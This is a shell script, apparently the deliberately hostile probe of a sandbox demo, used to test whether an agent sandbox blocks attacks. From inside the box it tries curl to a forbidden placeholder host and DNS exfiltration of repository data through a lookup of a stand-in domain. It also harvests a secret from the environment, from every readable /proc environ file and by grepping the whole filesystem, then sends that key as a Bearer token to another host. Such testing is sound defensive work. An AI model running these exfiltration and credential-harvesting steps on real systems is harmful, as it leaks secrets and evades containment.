# The hostile script of `microbox demo`. It runs inside the box, as the unprivileged user an
# agent runs as, in a repository that the demo invented, and tries three things. The names that
# stand in at-signs are filled in by the demo.
#
# It hands two files back in its patch. What it writes there never counts as proof that an
# attempt was stopped: for that the host looks at the events of the run.
set -u
mkdir -p microbox-demo
report=microbox-demo/report.txt
found=microbox-demo/found.txt

# 1. A website that nobody allowed.
curl -sS -m 20 -o /dev/null https://@FORBIDDEN_HOST@/ > /dev/null 2>&1 &&
  echo 'got-through forbidden_host' >> "$report"

# 2. Data of the repository, sent out as part of a name that is looked up.
code=$(sed -n 's/^access code: //p' customers.txt)
getent hosts "$code.@EXFIL_DOMAIN@" > /dev/null 2>&1 &&
  echo 'got-through dns_leak' >> "$report"

# 3. The key. First look for it: in this environment, in that of every process the script may
# read, and in every file it may read. `dem[o]`: the pattern must not match itself.
{
  printenv @KEY_NAME@
  for environ in /proc/[0-9]*/environ; do
    tr '\0' '\n' 2> /dev/null < "$environ"
  done
  find / \( -path /proc -o -path /sys -o -path /dev \) -prune -o -type f \
    -exec grep -a -h -o -E 'dummy-secret-dem[o]-[a-z0-9-]+' {} + 2> /dev/null
} | grep -a -E 'dummy-secret-dem[o]-|microbox-placeholder-' | sort -u > "$found"

# Then send what the box has to a website the box may visit, but the key is not for.
curl -fsS -m 20 -o /dev/null -H "Authorization: Bearer ${@KEY_NAME@:-}" https://@OTHER_HOST@/ \
  > /dev/null 2>&1 &&
  echo 'got-through key' >> "$report"

exit 0
